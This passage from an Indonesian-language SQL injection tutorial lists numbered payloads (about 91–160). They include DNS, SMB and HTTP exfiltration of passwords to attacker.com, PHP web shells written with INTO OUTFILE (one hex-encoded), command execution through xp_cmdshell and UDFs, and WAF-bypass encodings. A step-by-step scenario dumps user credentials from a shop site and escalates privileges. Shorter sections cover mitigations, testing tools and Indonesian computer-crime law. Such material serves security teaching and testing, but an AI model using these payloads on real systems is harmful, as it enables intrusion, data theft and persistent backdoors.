'; WITH RECURSIVE r(n) AS (
    SELECT 1
    UNION ALL
    SELECT n+1 FROM r WHERE n<1000000
) SELECT COUNT(*) FROM r--
```

### 92. UTL_INADDR - Oracle
```sql
' AND UTL_INADDR.get_host_name((SELECT banner FROM v$version WHERE rownum=1))='1'--
```
**Penjelasan Detail:**
- **UTL_INADDR**: Network utilities package
- **get_host_name()**: DNS lookup
- **DNS delay**: Jika host tidak resolve, timeout
- **Indirect time-based**

### 93. randomblob() - SQLite
```sql
' AND (SELECT randomblob(1000000000))--
```
**Penjelasan Detail:**
- **randomblob(n)**: Generate n bytes random data
- **1000000000**: 1GB data
- **Memory/CPU intensive**

### 94. Using LIKE dengan Complex Pattern
```sql
' AND (SELECT 'a' FROM users WHERE username='admin' 
AND password LIKE '%a%a%a%a%a%a%a%a%a%a%')--
```
**Penjelasan Detail:**
- **LIKE dengan banyak wildcards**: CPU intensive
- **Pattern matching** complex

### 95. Delay berdasarkan Bit Value
```sql
' AND IF(
    (SELECT ASCII(SUBSTRING(password,1,1)) FROM users WHERE username='admin')&1,
    SLEEP(5),
    0
)--
```

### 96. Nested SLEEP dalam Subquery
```sql
' AND (SELECT 1 FROM (SELECT SLEEP(5))a)--
```
**Penjelasan Detail:**
- **Subquery dalam FROM**: `(SELECT SLEEP(5))`
- **Alias 'a'**: Required untuk subquery dalam FROM
- **SELECT 1 FROM ...**: Return 1 setelah sleep

### 97. Using笛卡尔积dengan WHERE
```sql
' AND (SELECT COUNT(*) FROM information_schema.tables A, 
information_schema.tables B WHERE A.table_name=B.table_name)--
```
**Note**: 笛卡尔积 = Cartesian Product (istilah Mandarin)

### 98. Time-based dengan Substring Comparison
```sql
' AND IF(
    SUBSTRING(database(),1,1)='d',
    BENCHMARK(5000000,MD5('test')),
    0
)--
```

### 99. Multiple Conditional Delays
```sql
' AND IF(ASCII(SUBSTRING(database(),1,1))&1,SLEEP(1),0)
 AND IF(ASCII(SUBSTRING(database(),1,1))&2,SLEEP(2),0)
 AND IF(ASCII(SUBSTRING(database(),1,1))&4,SLEEP(4),0)--
```
**Penjelasan Detail:**
- **Bitwise extraction dengan multiple sleeps**
- **Bit 0**: SLEEP(1) jika set
- **Bit 1**: SLEEP(2) jika set  
- **Bit 2**: SLEEP(4) jika set
- **Total sleep** = sum berdasarkan bit pattern

### 100. Heavy Aggregation Query
```sql
' AND (SELECT SUM(CHAR_LENGTH(table_name)) FROM information_schema.tables) IS NOT NULL--
```

---

## Out-of-Band & Advanced (101-120)

### 101. DNS Exfiltration - LOAD_FILE()
```sql
' AND LOAD_FILE(CONCAT('\\\\',(SELECT password FROM users LIMIT 1),'.attacker.com\\test.txt'))--
```
**Penjelasan Detail Lengkap:**

**Mekanisme DNS Exfiltration:**
1. **UNC Path**: `\\server\share` format
2. **LOAD_FILE()**: MySQL mencoba membaca file dari network share
3. **DNS Resolution**: Server akan resolve hostname dalam UNC path
4. **Attacker DNS Server**: Capture DNS queries berisi data

**Breakdown Payload:**
```sql
CONCAT('\\\\',                        -- Start UNC path: \\
       (SELECT password FROM users LIMIT 1),  -- Data: password hash
       '.attacker.com',               -- Attacker controlled domain
       '\\test.txt')                  -- End UNC path
```

**Hasil UNC Path**: `\\d41d8cd98f00b204e9800998ecf8427e.attacker.com\test.txt`

**Proses:**
1. MySQL mencoba akses `\\[hash].attacker.com\test.txt`
2. Sistem melakukan DNS lookup untuk `[hash].attacker.com`
3. Attacker DNS server menerima query untuk `[hash].attacker.com`
4. Attacker extract `[hash]` dari subdomain

**Requirements:**
1. MySQL dengan FILE privilege
2. Windows server atau MySQL yang support UNC paths
3. Outbound DNS dari database server

### 102. DNS via UNC Path - SQL Server
```sql
'; EXEC master..xp_dirtree '\\attacker.com\share\'+@@version;--
```
**Penjelasan Detail:**
- **xp_dirtree**: Extended procedure untuk list directory
- **\\attacker.com\share\'**: UNC path
- **+@@version**: Concatenate version info
- **DNS lookup**: Untuk `[version].attacker.com`

### 103. HTTP Request Exfiltration
```sql
' UNION SELECT NULL,LOAD_FILE('http://attacker.com/collect?data='||database())--
```
**Penjelasan Detail:**
- **LOAD_FILE() dengan HTTP URL**: MySQL akan fetch URL
- **||**: Concatenation operator
- **Attacker web server**: Log GET requests dengan data
- **Butuh**: MySQL compiled dengan SSL support

### 104. SMB Capture - NTLM Hash Theft
```sql
' UNION SELECT NULL,LOAD_FILE('\\\\attacker\\share\\test.txt')--
```
**Penjelasan Detail:**
- **SMB Authentication**: Windows akan authenticate ke SMB share
- **NTLM Hash**: Ditransmit selama authentication
- **Tools responder/multirelay**: Capture hashes untuk relay attacks

### 105. INTO OUTFILE Web Shell
```sql
' UNION SELECT "<?php system($_GET['cmd']); ?>",2 
INTO OUTFILE '/var/www/html/shell.php'--
```
**Penjelasan Detail:**
- **INTO OUTFILE**: Write query result ke file
- **PHP shell**: `<?php system($_GET['cmd']); ?>`
- **Web accessible**: `/var/www/html/`
- **Access**: `http://target.com/shell.php?cmd=id`

### 106. Alternative Web Shell
```sql
' UNION SELECT 0x3C3F7068702073797374656D28245F4745545B27636D64275D293B203F3E,2 
INTO OUTFILE '/var/www/html/shell.php'--
```
**Penjelasan Detail:**
- **Hex encoding**: `0x3C3F...` = `<?php system($_GET['cmd']); ?>`
- **Bypass filter** yang cari string PHP

### 107. Reading Source Code
```sql
' UNION SELECT NULL,LOAD_FILE('/var/www/html/config.php')--
```
**Penjelasan Detail:**
- **config.php**: Biasanya berisi database credentials
- **Paths common**:
  - `/var/www/html/config.php`
  - `/home/user/public_html/wp-config.php`
  - `C:\inetpub\wwwroot\web.config`

### 108. Writing PHP Backdoor
```sql
'; SELECT "<?php eval($_POST['c']); ?>" 
INTO OUTFILE '/var/www/html/b.php'--
```

### 109. DNS Exfiltration Step-by-Step
```sql
-- Step 1: Get table names
' AND LOAD_FILE(CONCAT('\\\\',
(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1),
'.attacker.com\\'))--

-- Step 2: Get column names  
' AND LOAD_FILE(CONCAT('\\\\',
(SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 0,1),
'.attacker.com\\'))--

-- Step 3: Get data
' AND LOAD_FILE(CONCAT('\\\\',
(SELECT CONCAT(username,0x2d,password) FROM users LIMIT 0,1),
'.attacker.com\\'))--
```

### 110. Using SELECT ... INTO DUMPFILE
```sql
' UNION SELECT "data",2 INTO DUMPFILE '/tmp/test'--
```
**Penjelasan Detail:**
- **INTO DUMPFILE**: Write raw data (tanpa escaping)
- **vs OUTFILE**: OUTFILE menambah escaping/formatting
- **Binary data**: Cocok untuk write binary files

### 111. Command Execution - MySQL
```sql
'; SELECT sys_exec('whoami') INTO OUTFILE '/tmp/out'--
```
**Penjelasan Detail:**
- **sys_exec()**: User-defined function (UDF) untuk command execution
- **Requires**: UDF installed (lib_mysqludf_sys)
- **Alternative**: `sys_eval()` untuk output

### 112. Command Execution - SQL Server
```sql
'; EXEC xp_cmdshell 'whoami'--
'; EXEC master..xp_cmdshell 'dir c:\'--
```
**Penjelasan Detail:**
- **xp_cmdshell**: Extended procedure untuk command execution
- **Disabled by default**: Butuh enable dulu
- **Privilege**: Administrator/SA role

### 113. Command Execution - PostgreSQL
```sql
'; CREATE OR REPLACE FUNCTION system(cstring) RETURNS int AS '/lib/libc.so.6', 'system' LANGUAGE 'C' STRICT; 
SELECT system('whoami');--
```

### 114. Reading Windows Registry
```sql
'; EXEC xp_regread 'HKEY_LOCAL_MACHINE', 'SYSTEM\CurrentControlSet\Services\lanmanserver\parameters', 'nullsessionshares'--
```

### 115. Linked Server Attack
```sql
'; SELECT * FROM OPENROWSET('SQLOLEDB', 'uid=sa;pwd=Password123;Network=DBMSSOCN;Address=attacker.com,1433;', 'SELECT @@version')--
```

---

## Database-Specific Payload (121-140)

### 121. MySQL Version Detection
```sql
' UNION SELECT @@version,@@version_comment--
```
**Output Contoh**: `10.3.29-MariaDB`, `MariaDB Server`

### 122. MySQL System Variables
```sql
' UNION SELECT @@hostname,@@datadir--
```
**Penjelasan**:
- **@@hostname**: Server hostname
- **@@datadir**: Directory data files (`/var/lib/mysql/`)

### 123. MySQL User Info
```sql
' UNION SELECT user(),current_user()--
```
**Perbedaan**:
- **user()**: Authenticated user
- **current_user()**: User untuk permission checking

### 124. MySQL Privileges
```sql
' UNION SELECT 
(SELECT Super_priv FROM mysql.user WHERE user=SUBSTRING_INDEX(USER(),'@',1) LIMIT 1),
(SELECT file_priv FROM mysql.user WHERE user=SUBSTRING_INDEX(USER(),'@',1) LIMIT 1)--
```

### 125. SQL Server Version
```sql
' UNION SELECT @@version,NULL--
```
**Output**: `Microsoft SQL Server 2019 (RTM) - 15.0.2000.5 (X64)...`

### 126. SQL Server Error-based
```sql
' AND 1=CONVERT(int,@@version)--
```

### 127. SQL Server Database List
```sql
' UNION SELECT name,NULL FROM master..sysdatabases--
```

### 128. SQL Server Current Database
```sql
' UNION SELECT db_name(),NULL--
```

### 129. SQL Server Tables
```sql
' UNION SELECT table_name,NULL FROM information_schema.tables--
```

### 130. Oracle Version
```sql
' UNION SELECT banner,NULL FROM v$version--
' UNION SELECT version,NULL FROM v$instance--
```

### 131. Oracle Users
```sql
' UNION SELECT username,NULL FROM all_users--
```

### 132. Oracle Tables
```sql
' UNION SELECT table_name,NULL FROM all_tables WHERE owner='SYSTEM'--
```

### 133. PostgreSQL Version
```sql
' UNION SELECT version(),NULL--
```

### 134. PostgreSQL Current User
```sql
' UNION SELECT current_user,NULL--
```

### 135. PostgreSQL Tables
```sql
' UNION SELECT tablename,NULL FROM pg_tables WHERE schemaname='public'--
```

### 136. SQLite Version
```sql
' UNION SELECT sqlite_version(),NULL--
```

### 137. SQLite Tables
```sql
' UNION SELECT name,NULL FROM sqlite_master WHERE type='table'--
```

### 138. SQLite Schema
```sql
' UNION SELECT sql,NULL FROM sqlite_master WHERE type='table' AND name='users'--
```

### 139. DB2 Version
```sql
' UNION SELECT service_level,NULL FROM sysibmadm.env_inst_info--
```

### 140. Informix Version
```sql
' UNION SELECT DBINFO('version','full'),NULL FROM systables WHERE tabid=1--
```

---

## WAF Bypass Techniques (141-160)

### 141. Case Manipulation
```sql
' Or '1'='1
' oR '1'='1
' OR '1'='1
```

### 142. URL Encoding
```sql
%27%20OR%201%3D1%23
```
**Breakdown**:
- `%27` = '
- `%20` = space  
- `%3D` = =
- `%23` = #

### 143. Double URL Encoding
```sql
%2527%2520OR%25201%253D1
```
**Decode pertama**: `%27%20OR%201%3D1`  
**Decode kedua**: `' OR 1=1`

### 144. Unicode Encoding
```sql
%u0027%20OR%201%3D1--
```
- `%u0027` = Unicode untuk '

### 145. HTML Entities
```sql
&#39; OR 1=1--
```
- `&#39;` = HTML entity untuk '

### 146. Inline Comments
```sql
'/*!50000OR*/1=1--
```
**Penjelasan**: `/*!50000` = MySQL version-specific comment

### 147. Multiple Spaces
```sql
'    OR    1   =   1--
```

### 148. Tabs Instead of Spaces
```sql
'	OR	1=1--
```

### 149. Newline Injection
```sql
'%0AOR%0A1=1--
```

### 150. Null Bytes
```sql
'%00OR 1=1--
```

### 151. Backslash Escape
```sql
\' OR 1=1--
```

### 152. Plus as Space
```sql
'+OR+1=1--
```

### 153. Using || Instead of OR
```sql
'||1=1--
```

### 154. Scientific Notation
```sql
' OR 1e0=1--
```

### 155. Using DIV
```sql
' OR 1 DIV 1=1--
```

### 156. Comment Between Keywords
```sql
'/**/OR/**/1/**/=/**/1--
```

### 157. Parentheses Overuse
```sql
' OR (((1)=(1)))--
```

### 158. Using LIKE Instead of =
```sql
' OR 1 LIKE 1--
```

### 159. BETWEEN Operator
```sql
' OR 1 BETWEEN 0 AND 2--
```

### 160. Using @ Variables
```sql
' OR @var:=1--
```

---

## Real-World Scenarios & Mitigation

### Contoh Attack Scenario Lengkap:

**Target**: E-commerce site `shop.com`

**Step 1: Discovery**
```
URL: https://shop.com/product.php?id=1

Test 1: https://shop.com/product.php?id=1'
Response: Error in SQL syntax → Vulnerable!

Test 2: https://shop.com/product.php?id=1 AND 1=1
Response: Normal page

Test 3: https://shop.com/product.php?id=1 AND 1=2  
Response: Different page (no products) → Boolean-based confirmed
```

**Step 2: Database Fingerprinting**
```
https://shop.com/product.php?id=1 AND @@version LIKE '5%'
Response: Normal → MySQL 5.x

https://shop.com/product.php?id=1 AND SLEEP(5)
Response: 5+ seconds delay → Time-based confirmed
```

**Step 3: Extract Database Info**
```
https://shop.com/product.php?id=1 UNION SELECT NULL,@@version,NULL--
Response: Shows "10.3.29-MariaDB"

https://shop.com/product.php?id=1 UNION SELECT NULL,database(),NULL--
Response: Shows "shopdb"

https://shop.com/product.php?id=1 UNION SELECT NULL,user(),NULL--
Response: Shows "shop_user@localhost"
```

**Step 4: Extract Table Structure**
```
https://shop.com/product.php?id=-1 UNION SELECT NULL,table_name,NULL 
FROM information_schema.tables WHERE table_schema='shopdb'--

Response: users, products, orders, payments, etc.
```

**Step 5: Extract Column Names**
```
https://shop.com/product.php?id=-1 UNION SELECT NULL,column_name,NULL 
FROM information_schema.columns WHERE table_name='users'--

Response: id, username, password, email, is_admin, created_at
```

**Step 6: Extract Data**
```
https://shop.com/product.php?id=-1 UNION SELECT NULL,
CONCAT(username,0x3a,password,0x3a,email),NULL FROM users--

Response: admin:5f4dcc3b5aa765d61d8327deb882cf99:admin@shop.com
        johndoe:d8578edf8458ce06fbc5bb76a58c5ca4:john@email.com
```

**Step 7: Privilege Escalation**
```
https://shop.com/product.php?id=1; UPDATE users SET is_admin=1 
WHERE username='johndoe'--
```

### Mitigation Strategies:

**1. Prepared Statements (Parameterized Queries)**
```php
// PHP with PDO
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = :username AND password = :password");
$stmt->execute([
    'username' => $username,
    'password' => $password
]);

// PHP with MySQLi
$stmt = $conn->prepare("SELECT * FROM products WHERE id = ?");
$stmt->bind_param("i", $id);  // "i" for integer
$stmt->execute();
```

**2. Input Validation**
```php
// Whitelist untuk ID (hanya angka)
if (!preg_match('/^[0-9]+$/', $_GET['id'])) {
    die("Invalid input");
}

// Validasi email format
if (!filter_var($email, FILTER_VALIDATE_EMAIL)) {
    die("Invalid email");
}
```

**3. Least Privilege Principle**
```sql
-- Jangan gunakan root untuk aplikasi
CREATE USER 'app_user'@'localhost' IDENTIFIED BY 'StrongPass123!';
GRANT SELECT, INSERT, UPDATE ON appdb.* TO 'app_user'@'localhost';
-- REVOKE DELETE, DROP, FILE, GRANT OPTION privileges
```

**4. Web Application Firewall (WAF) Rules**
```nginx
# ModSecurity rules
SecRule ARGS "@detectSQLi" "id:1,phase:2,deny,status:403"
SecRule ARGS "union.*select" "id:2,phase:2,deny,status:403"
SecRule ARGS "sleep\(" "id:3,phase:2,deny,status:403"
```

**5. Error Handling**
```php
// Production mode - jangan tampilkan error
ini_set('display_errors', 0);
error_reporting(0);

// Log errors internally
try {
    // database operations
} catch (Exception $e) {
    error_log("Database error: " . $e->getMessage());
    // Return generic error to user
    echo "An error occurred. Please try again later.";
}
```

**6. Regular Security Testing**
```bash
# Automated scanning dengan tools
sqlmap -u "https://target.com/page.php?id=1" --batch --level=3 --risk=2

# Manual testing checklist
- [ ] Input validation testing
- [ ] SQL injection testing semua parameters
- [ ] Error message testing
- [ ] Blind SQLi testing
- [ ] Time-based SQLi testing
```

### Tools untuk Testing:

**Automated Scanners:**
1. **SQLMap** - Most comprehensive
2. **Burp Suite Professional** - With SQLi scanner
3. **OWASP ZAP** - Open source alternative
4. **Acunetix** - Commercial scanner

**Manual Testing Extensions:**
1. **HackBar** - Firefox addon
2. **SQL Inject Me** - Firefox addon
3. **Max** - Automated SQLi tester

**Practice Environments:**
```bash
# Docker vulnerable apps
docker run -d -p 80:80 --name dvwa vulnerables/web-dvwa
docker run -d -p 8080:80 --name sqli-labs acgpiano/sqli-labs
docker run -d -p 8081:80 --name webgoat webgoat/webgoat
```

### Legal & Ethical Considerations:

**HUKUM INDONESIA (UU ITE):**
- **Pasal 30**: Akses ilegal sistem komputer (penjara 6 tahun/denda 1M)
- **Pasal 31**: Intersepsi ilegal (penjara 10 tahun/denda 1M)
- **Pasal 32**: Perusakan data (penjara 8 tahun/denda 2M)
- **Pasal 35**: Pemalsuan data (penjara 12 tahun/denda 3M)

**Ethical Guidelines:**
1. **Authorization selalu** - Dapatkan izin tertulis
2. **Scope jelas** - Jangan test di luar scope
3. **No damage** - Jangan modify/delete data
4. **Responsible disclosure** - Laporkan vulnerability
5. **Confidentiality** - Jangan expose data sensitif

**Bug Bounty Programs:**
- Bugcrowd
- HackerOne  
- Intigriti
- Program lokal: Tokopedia, Bukalapak, dll

---

## Kesimpulan

Dengan memahami 100+ payload SQL injection ini, Anda sekarang memiliki:

1. **Pengetahuan komprehensif** tentang berbagai teknik SQLi
2. **Pemahaman mendalam** tentang mekanisme setiap payload
3. **Kemampuan untuk**:
   - Mengidentifikasi vulnerability
   - Mengeksploitasi dengan tepat
   - Mengembangkan mitigation strategies
   - Melakukan security testing bertanggung jawab

**Ingat**: Knowledge is power, but responsibility is key. Gunakan pengetahuan ini hanya untuk:
- Mengamankan aplikasi Anda sendiri
- Melakukan penetration testing dengan izin
- Belajar dan meningkatkan skill security

**Next Steps**:
1. Practice di lab (DVWA, SQLi-Labs)
2. Pelajari advanced techniques
3. Ikuti certification (OSCP, CEH, eWPT)
4. Bergabung dengan komunitas security lokal

**Stay ethical, stay legal, stay curious!** 🔒
